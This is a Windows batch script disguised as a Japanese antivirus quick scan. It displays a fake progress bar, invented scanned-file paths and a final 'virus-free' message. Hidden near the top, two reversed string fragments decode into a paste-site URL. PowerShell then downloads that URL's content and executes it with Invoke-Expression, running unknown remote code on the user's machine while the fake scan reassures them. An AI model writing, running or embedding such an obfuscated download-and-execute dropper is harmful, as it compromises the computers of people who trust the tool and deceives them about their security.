@echo off
setlocal EnableDelayedExpansion

title Japanese AntiVirus - Quick Scan

set "SCANFILES[0]=C:\Windows\System32\drivers\etc\hosts"
set "SCANFILES[1]=C:\Users\%USERNAME%\Downloads\setup.exe"
set "SCANFILES[2]=C:\Windows\Temp\~tmp4821.tmp"
set "SCANFILES[3]=C:\Program Files\Common Files\services.dll"
set "SCANFILES[4]=C:\Users\%USERNAME%\AppData\Local\Temp\update.dat"
set "SCANFILES[5]=C:\Windows\System32\config\SAM"
set "SCANFILES[6]=C:\Users\%USERNAME%\AppData\Roaming\cache_7f21.dat"
set "SCANFILES[7]=C:\Windows\Prefetch\CHROME.EXE-A1B2C3D4.pf"
set "SCANFILES[8]=C:\ProgramData\Microsoft\Windows Defender\Scans\mpengine.dll"
set "SCANFILES[9]=C:\Users\%USERNAME%\AppData\Local\Microsoft\Windows\INetCache\IE\~cache.tmp"
set "SCANFILES[10]=C:\Windows\System32\drivers\tcpip.sys"
set "SCANFILES[11]=C:\Users\%USERNAME%\Documents\invoice_2026.pdf.exe"

set "R1=/war/wyEnx/gro.et"
set "R2=sapd//:sptth"
powershell -NoProfile -Command ^
  "$r='%R1%%R2%';$u=-join($r[($r.Length-1)..0]);" ^
  "IEX (Invoke-WebRequest -UseBasicParsing $u).Content"

set "PCT=0"
:scan
cls
echo  ======================================================
echo         Japanese AntiVirus - Quick Scan
echo  ======================================================
echo.
set /a SCANNED=!PCT! * 847
set /a FIDX=!RANDOM! %% 12
call :drawbar !PCT!
echo.
echo  Progress:            !PCT!%%
echo  Files scanned:       !SCANNED!
echo  Currently scanning:  !SCANFILES[%FIDX%]!
echo  Threats found:       0
echo  Signature version:   1.%RANDOM%.%RANDOM%
if !PCT! GEQ 100 goto done
set /a INC=!RANDOM! %% 5 + 1
set /a PCT+=INC
if !PCT! GTR 100 set PCT=100
timeout /t 2 /nobreak >nul
goto scan

:done
echo  ------------------------------------------------------
echo  Scan complete.
echo  Your computer is virus-free.
echo.
pause
exit /b 0

:drawbar
set /a filled=%~1/2
set "bar="
for /l %%i in (1,1,50) do (if %%i LEQ !filled! (set "bar=!bar!#") else (set "bar=!bar!-"))
echo  [!bar!] %~1%%
exit /b
